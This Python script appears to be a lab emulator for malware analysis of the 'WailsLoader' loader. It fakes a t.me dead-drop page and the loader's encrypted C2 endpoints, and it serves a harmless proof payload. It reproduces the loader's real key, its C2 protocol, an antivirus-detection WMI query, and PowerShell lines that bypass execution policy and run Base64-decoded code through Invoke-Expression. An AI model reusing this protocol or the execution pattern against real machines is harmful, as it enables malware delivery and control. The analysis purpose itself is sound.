#!/usr/bin/env python3
"""
WailsLoader (2FA Code Engine, 65bb68bc...) lab C2 emulator.

Plays the two servers the loader talks to, so its real code path can be observed in an
ISOLATED analysis VM without touching actor infrastructure:
  1) a fake "t.me" invite page (HTTPS) carrying the dead-drop value between fa2af markers
  2) the stage-1 C2 (HTTP): /config, /changelog, payload, /uptime, /brand, /expect, /comp ...

All responses are encrypted the way the loader expects:
  key = SHA-256(hex_decode("866869b2...9a53b83")), AES-256-GCM, nonce prepended,
  wire format = {"enc": Base64(nonce || ciphertext || tag)}   (struct { Enc string `json:"enc"` })
The delivered payload is a HARMLESS PowerShell snippet (writes whoami to %TEMP%).

Commands:
  python wailsloader_c2_emu.py gencerts            # ca.crt/ca.key + t.me cert (run once)
  python wailsloader_c2_emu.py serve [options]     # start both servers
  python wailsloader_c2_emu.py selftest            # offline check of the wire format

Options for serve:
  --c2-host c2.lab      (IP or hostname the VM resolves to this server; default 127.0.0.1)
  --c2-port 80   --tme-port 443        (ports < 1024 need root on Linux)
  --check-av            enforce the AV gate (WMI AntiVirusProduct; only Windows Defender passes)
  --faq-status 200      HTTP status for <base>/faq (IsE() returns true only on 200)
  --no-wrap             send a bare JSON string instead of {"enc": "..."} (wrapper confirmed for /config)
  --payload-format raw|json-b64   (default raw: confirmed, Do() decrypts the body bytes directly)
  --nonce 12                       (cipher.NewGCM default; change if Decrypt uses another size)
  --log emu_log.jsonl

TLS facts (static analysis):
  - GetCont (t.me) uses Go's DEFAULT transport -> validates against the Windows root store.
    The lab CA must be trusted in the VM: certutil -addstore -f Root ca.crt (remove afterwards).
  - GetConfig, IsE and the payload client use a custom transport with InsecureSkipVerify=true,
    so the C2 itself could even be HTTPS with any certificate. Plain HTTP is used here.

Lab setup (Linux router/DNS for the isolated Windows VM, VM snapshot first):
  - DNS: t.me and the C2 hostname (e.g. c2.lab) -> this server's lab IP.
  - sudo python3 wailsloader_c2_emu.py serve --c2-host c2.lab
  - Capture on the router's lab interface: sudo tcpdump -i <lab_if> -w wl_emu.pcap
"""
import base64
import datetime
import hashlib
import http.server
import json
import os
import socketserver
import ssl
import sys
import threading

KEY_STRING = "866869b20feeb5f73692cf38de51759c6d3051b92c7048dc7fc5ebdcd9a53b83"
STATIC_ADDR = "0xa560979152cd0584a1902271b0B0FD11C017a8B0"
DERIVED_ADDR = "0xEb5D490443cDEd405360745C027B4d8D849b3A1E"   # AddrFromKey(KEY_STRING), EIP-55
TME_PATH = "/+n_A3yiwNZa5kZmRi"

# Telemetry codes seen in main.(*App).Do (meaning from static analysis)
CODES = {
    "198": "disabled (enable=false), exit", "231": "trigger process: enum error",
    "232": "trigger process: not found", "233": "trigger process: found",
    "234": "/changelog GET error", "235": "read error", "236": "decrypt error",
    "200": "payload request error", "201": "payload read error", "223": "payload decrypt error",
    "203": "/roadmap command start error", "214": "/roadmap command started",
    "229": "/roadmap skipped (validation false)", "202": "ps1 start error", "207": "ps1 started",
    "204": "exe write error", "206": "exe launched", "225": "msi write error",
    "226": "launch helper error", "227": "msi launched", "216": "dll write error",
    "217": "dll_mi_main helper error", "218": "dll_mi_main launched", "219": "rundll32 write error",
    "220": "rundll32 helper error", "221": "rundll32 launched",
    "228": "IsE: GET <base>/faq error",
    "100": "startup: dead drop resolved (GetCont OK)",
    "244": "startup: GetConfig error (config NOT applied)",
    "212": "startup: RunMeElevated failed -> os.Exit(0)",
    "213": "startup: RunMeElevated OK",
    "230": "onShut: app shutting down",
}

# Harmless stage: proves execution, nothing else.
PAYLOAD_PS = (
    "$o = Join-Path $env:TEMP 'wl_emu_proof.txt'; "
    "('WailsLoader emulator payload executed at ' + (Get-Date -Format o)) | Out-File $o; "
    "whoami | Out-File -Append $o"
)
# ps1 mode: script = trim(prefix) + Base64(payload) + trim(suffix), fed to /brand's command on stdin
PS1_PREFIX = "$s=[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('"
PS1_SUFFIX = "')); Invoke-Expression $s"
BRAND_VARIANTS = [  # same behaviour, different lengths, so one is always mod-3 aligned
    "powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass -Command -",
    "powershell.exe -NoProfile -NonInteractive -NoLogo -ExecutionPolicy Bypass -Command -",
    "powershell.exe -NoProfile -NonInteractive -NoLogo -Sta -ExecutionPolicy Bypass -Command -",
]


def aligned(candidates, nonce_size=12):
    for c in candidates:
        if (nonce_size + len(c.encode()) + 16) % 3 == 0:
            return c
    raise RuntimeError("no aligned variant")


BRAND_CMD = BRAND_VARIANTS[0]


def derive_key():
    return hashlib.sha256(bytes.fromhex(KEY_STRING)).digest()


def encrypt(pt: bytes, nonce_size: int) -> bytes:
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM
    if nonce_size == 12:
        nonce = os.urandom(12)
        return nonce + AESGCM(derive_key()).encrypt(nonce, pt, None)
    # Non-standard nonce sizes need the lower-level GCM mode.
    from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
    nonce = os.urandom(nonce_size)
    enc = Cipher(algorithms.AES(derive_key()), modes.GCM(nonce)).encryptor()
    ct = enc.update(pt) + enc.finalize()
    return nonce + ct + enc.tag


def wire(pt: bytes, nonce_size: int, pad_char: bytes = None) -> bytes:
    """JSON string of Base64(nonce||ct||tag) - format used by /config, /changelog, /uptime...

    GetConfig decodes with a *base64.Encoding held in a global initialised at runtime
    (Std / RawStd / URL / RawURL not confirmed). To be valid for all four we:
      - pad the plaintext so the blob length is a multiple of 3 (no '=' padding), and
      - retry random nonces until the encoding has no '+' or '/' (identical in both alphabets).
    pad_char is appended to the plaintext (whitespace is legal after JSON).
    """
    while (nonce_size + len(pt) + 16) % 3:
        if pad_char is None:
            raise ValueError("plaintext not length-aligned and no safe pad char for this endpoint")
        pt += pad_char
    for _ in range(200000):
        enc = base64.b64encode(encrypt(pt, nonce_size)).decode()
        if "+" not in enc and "/" not in enc and "=" not in enc:
            # GetConfig unmarshals the body into  struct { Enc string `json:"enc"` }  (type @ 0x140A79080)
            return json.dumps({State.wrap_key: enc}).encode() if State.wrap_key else json.dumps(enc).encode()
    raise RuntimeError("could not find an alphabet-neutral encoding")


# /changelog: field0 = WMI query, field1 = namespace (failureIF.func1 -> wmi.Query(f0, &r, nil, f1)).
# Records: DisplayName, ProductState. checkup() exempts exactly "windows defender" and fails on any
# other provider with real-time protection on. Enforced only when check_av = true.
CHANGELOG_VARIANTS = [  # extra spaces inside the WQL are harmless; ends stay clean
    "SELECT displayName, productState FROM AntiVirusProduct|root\\SecurityCenter2",
    "SELECT  displayName, productState FROM AntiVirusProduct|root\\SecurityCenter2",
    "SELECT  displayName,  productState FROM AntiVirusProduct|root\\SecurityCenter2",
]
CHANGELOG = CHANGELOG_VARIANTS[0]


class State:
    wrap_key = "enc"      # confirmed for /config; --no-wrap sends a bare JSON string instead
    check_av = False
    faq_status = 200
    c2_base = ""
    payload_format = "raw"
    nonce = 12
    log_path = "emu_log.jsonl"
    lock = threading.Lock()


def log(entry):
    entry["ts"] = datetime.datetime.now().isoformat(timespec="seconds")
    line = json.dumps(entry, ensure_ascii=False)
    print(line, flush=True)
    with State.lock, open(State.log_path, "a", encoding="utf-8") as fh:
        fh.write(line + "\n")


def config_json() -> bytes:
    # Field names from the Go type metadata used by GetConfig's json.Unmarshal.
    return json.dumps({
        "type": "ps1",
        "dll_cap_func": "",
        "trigger_process": "",
        "check_av": State.check_av,  # True = enforce the AV gate (only Windows Defender allowed)
        "enable_uac": False,   # no elevation prompt
        "enable": True,        # otherwise Do() sends 198 and returns
        "enable_ex": False,    # skip /roadmap preliminary command
    }).encode()


class TmeHandler(http.server.BaseHTTPRequestHandler):
    server_version = "nginx"
    sys_version = ""

    def log_message(self, *a):
        pass

    def do_GET(self):
        log({"srv": "t.me", "method": "GET", "path": self.path,
             "ua": self.headers.get("User-Agent"), "headers": dict(self.headers)})
        # Base must not start/end with f, a or 2 (strings.Trim cutset in GetCont).
        html = ("<!DOCTYPE html><html><head><title>Telegram: Join Group Chat</title>"
                '<meta property="og:title" content="Join group">'
                '<meta property="og:description" content="fa2af%sfa2af">'
                "</head><body>lab emulator</body></html>" % State.c2_base)
        body = html.encode()
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)


class C2Handler(http.server.BaseHTTPRequestHandler):
    server_version = "nginx"
    sys_version = ""

    def log_message(self, *a):
        pass

    def _send(self, body: bytes, ctype="application/json"):
        self.send_response(200)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def _route(self, method):
        length = int(self.headers.get("Content-Length") or 0)
        req_body = self.rfile.read(length) if length else b""
        path = self.path.split("?", 1)[0].rstrip("/")
        low = path.lower()  # Do() lowercases its URLs, GetConfig does not
        base_path = "/%s/%s" % (STATIC_ADDR.lower(), DERIVED_ADDR.lower())
        suffix = low[len(base_path):] if low.startswith(base_path) else None

        entry = {"srv": "c2", "method": method, "path": self.path,
                 "ua": self.headers.get("User-Agent")}
        for h in ("expectd", "ch", "auth", "X-Instance-Id"):
            if self.headers.get(h) is not None:
                entry[h] = self.headers.get(h)
        if "expectd" in entry:
            entry["meaning"] = CODES.get(entry["expectd"], "unknown code")
        if req_body:
            entry["body"] = req_body[:2000].decode("utf-8", errors="replace")
        if suffix is None:
            entry["note"] = "path does not start with the expected /<static>/<derived> base"

        n = State.nonce
        if suffix == "/config":
            body = wire(config_json(), n, b" ")              # trailing JSON whitespace is legal
        elif suffix == "/changelog":
            body = wire(aligned(CHANGELOG_VARIANTS, n).encode(), n)
        elif suffix == "/faq":                        # IsE(): true only on HTTP 200
            entry["served"] = "/faq -> %d" % State.faq_status
            log(entry)
            self.send_response(State.faq_status)
            self.send_header("Content-Length", "0")
            self.end_headers()
            return
        elif suffix == "":                            # payload = GET on the base URL itself
            raw = encrypt(PAYLOAD_PS.encode(), n)
            body = raw if State.payload_format == "raw" else json.dumps(base64.b64encode(raw).decode()).encode()
            entry["served"] = "payload (%s)" % State.payload_format
            log(entry)
            return self._send(body, "application/octet-stream")
        elif suffix == "/uptime":
            body = wire(("%s|%s" % (PS1_PREFIX, PS1_SUFFIX)).encode(), n, b" ")  # trimmed by Do()
        elif suffix == "/brand":
            body = wire(aligned(BRAND_VARIANTS, n).encode(), n)
        elif suffix in ("/expect", "/comp"):
            body = b"{}"
        else:
            body = b"{}"
            entry["note"] = entry.get("note", "unhandled path")
        entry["served"] = entry.get("served", suffix if suffix is not None else "?")
        log(entry)
        self._send(body)

    def do_GET(self):
        self._route("GET")

    def do_POST(self):
        self._route("POST")


class ThreadedServer(socketserver.ThreadingMixIn, http.server.HTTPServer):
    daemon_threads = True
    allow_reuse_address = True


def gencerts():
    from cryptography import x509
    from cryptography.hazmat.primitives import hashes, serialization
    from cryptography.hazmat.primitives.asymmetric import rsa
    from cryptography.x509.oid import NameOID
    now = datetime.datetime.now(datetime.timezone.utc)
    ca_key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    ca_name = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, "WailsLoader Lab CA (do not trust outside the lab)")])
    ca = (x509.CertificateBuilder().subject_name(ca_name).issuer_name(ca_name)
          .public_key(ca_key.public_key()).serial_number(x509.random_serial_number())
          .not_valid_before(now - datetime.timedelta(days=1)).not_valid_after(now + datetime.timedelta(days=30))
          .add_extension(x509.BasicConstraints(ca=True, path_length=0), critical=True)
          .add_extension(x509.KeyUsage(True, False, False, False, False, True, True, False, False), critical=True)
          .sign(ca_key, hashes.SHA256()))
    key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    cert = (x509.CertificateBuilder()
            .subject_name(x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, "t.me")]))
            .issuer_name(ca_name).public_key(key.public_key()).serial_number(x509.random_serial_number())
            .not_valid_before(now - datetime.timedelta(days=1)).not_valid_after(now + datetime.timedelta(days=30))
            .add_extension(x509.SubjectAlternativeName([x509.DNSName("t.me")]), critical=False)
            .add_extension(x509.ExtendedKeyUsage([x509.oid.ExtendedKeyUsageOID.SERVER_AUTH]), critical=False)
            .sign(ca_key, hashes.SHA256()))
    pem = serialization.Encoding.PEM
    open("ca.crt", "wb").write(ca.public_bytes(pem))
    open("ca.key", "wb").write(ca_key.private_bytes(pem, serialization.PrivateFormat.TraditionalOpenSSL,
                                                     serialization.NoEncryption()))
    open("tme.crt", "wb").write(cert.public_bytes(pem))
    open("tme.key", "wb").write(key.private_bytes(pem, serialization.PrivateFormat.TraditionalOpenSSL,
                                                  serialization.NoEncryption()))
    print("Wrote ca.crt, ca.key, tme.crt, tme.key (valid 30 days).")
    print("Install in the VM (admin):  certutil -addstore -f Root ca.crt")
    print("Remove afterwards:          certutil -delstore Root \"WailsLoader Lab CA (do not trust outside the lab)\"")


def serve(args):
    def opt(name, default):
        return args[args.index(name) + 1] if name in args else default
    c2_host = opt("--c2-host", "127.0.0.1")
    c2_port = int(opt("--c2-port", "80"))
    tme_port = int(opt("--tme-port", "443"))
    State.payload_format = opt("--payload-format", "raw")
    State.nonce = int(opt("--nonce", "12"))
    State.log_path = opt("--log", "emu_log.jsonl")
    State.check_av = "--check-av" in args
    if "--no-wrap" in args:
        State.wrap_key = ""
    State.faq_status = int(opt("--faq-status", "200"))
    State.c2_base = "http://%s" % c2_host if c2_port == 80 else "http://%s:%d" % (c2_host, c2_port)
    if State.c2_base[0] in "fa2" or State.c2_base[-1] in "fa2":
        sys.exit("C2 base must not start/end with f, a or 2 (cutset Trim in GetCont)")

    c2 = ThreadedServer(("0.0.0.0", c2_port), C2Handler)
    tme = ThreadedServer(("0.0.0.0", tme_port), TmeHandler)
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    ctx.load_cert_chain("tme.crt", "tme.key")
    tme.socket = ctx.wrap_socket(tme.socket, server_side=True)
    threading.Thread(target=c2.serve_forever, daemon=True).start()
    print("t.me  : https://t.me:%d%s  -> dead drop value %s" % (tme_port, TME_PATH, State.c2_base))
    print("C2    : %s/%s/%s/..." % (State.c2_base, STATIC_ADDR, DERIVED_ADDR))
    print("Mode  : ps1 (harmless), wrapper=%s, payload-format=%s, nonce=%d, check_av=%s, /faq=%d, log=%s"
          % (State.wrap_key or "none", State.payload_format, State.nonce, State.check_av, State.faq_status, State.log_path))
    print("Proof : %TEMP%\\wl_emu_proof.txt if the payload runs\n")
    try:
        tme.serve_forever()
    except KeyboardInterrupt:
        pass


def selftest():
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM
    for v in (aligned(CHANGELOG_VARIANTS), aligned(BRAND_VARIANTS)):
        assert not v.endswith(" ") and json.loads(wire(v.encode(), 12))["enc"]
    w = wire(config_json(), 12, b" ")
    enc = json.loads(w)["enc"]
    assert not set(enc) & set("+/=") and len(enc) % 4 == 0
    for dec in (base64.b64decode, base64.urlsafe_b64decode):   # Std/RawStd and URL/RawURL agree
        assert dec(enc) == base64.b64decode(enc)
    blob = base64.b64decode(enc)
    pt = AESGCM(derive_key()).decrypt(blob[:12], blob[12:], None)
    assert json.loads(pt)["type"] == "ps1"
    from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
    b16 = encrypt(b"x", 16)
    dec = Cipher(algorithms.AES(derive_key()), modes.GCM(b16[:16], b16[-16:])).decryptor()
    assert dec.update(b16[16:-16]) + dec.finalize() == b"x"
    script = PS1_PREFIX.strip() + base64.b64encode(PAYLOAD_PS.encode()).decode() + PS1_SUFFIX.strip()
    assert "FromBase64String" in script
    print("selftest OK")


if __name__ == "__main__":
    a = sys.argv[1:]
    if not a:
        print(__doc__)
    elif a[0] == "gencerts":
        gencerts()
    elif a[0] == "serve":
        serve(a[1:])
    elif a[0] == "selftest":
        selftest()
    else:
        print(__doc__)
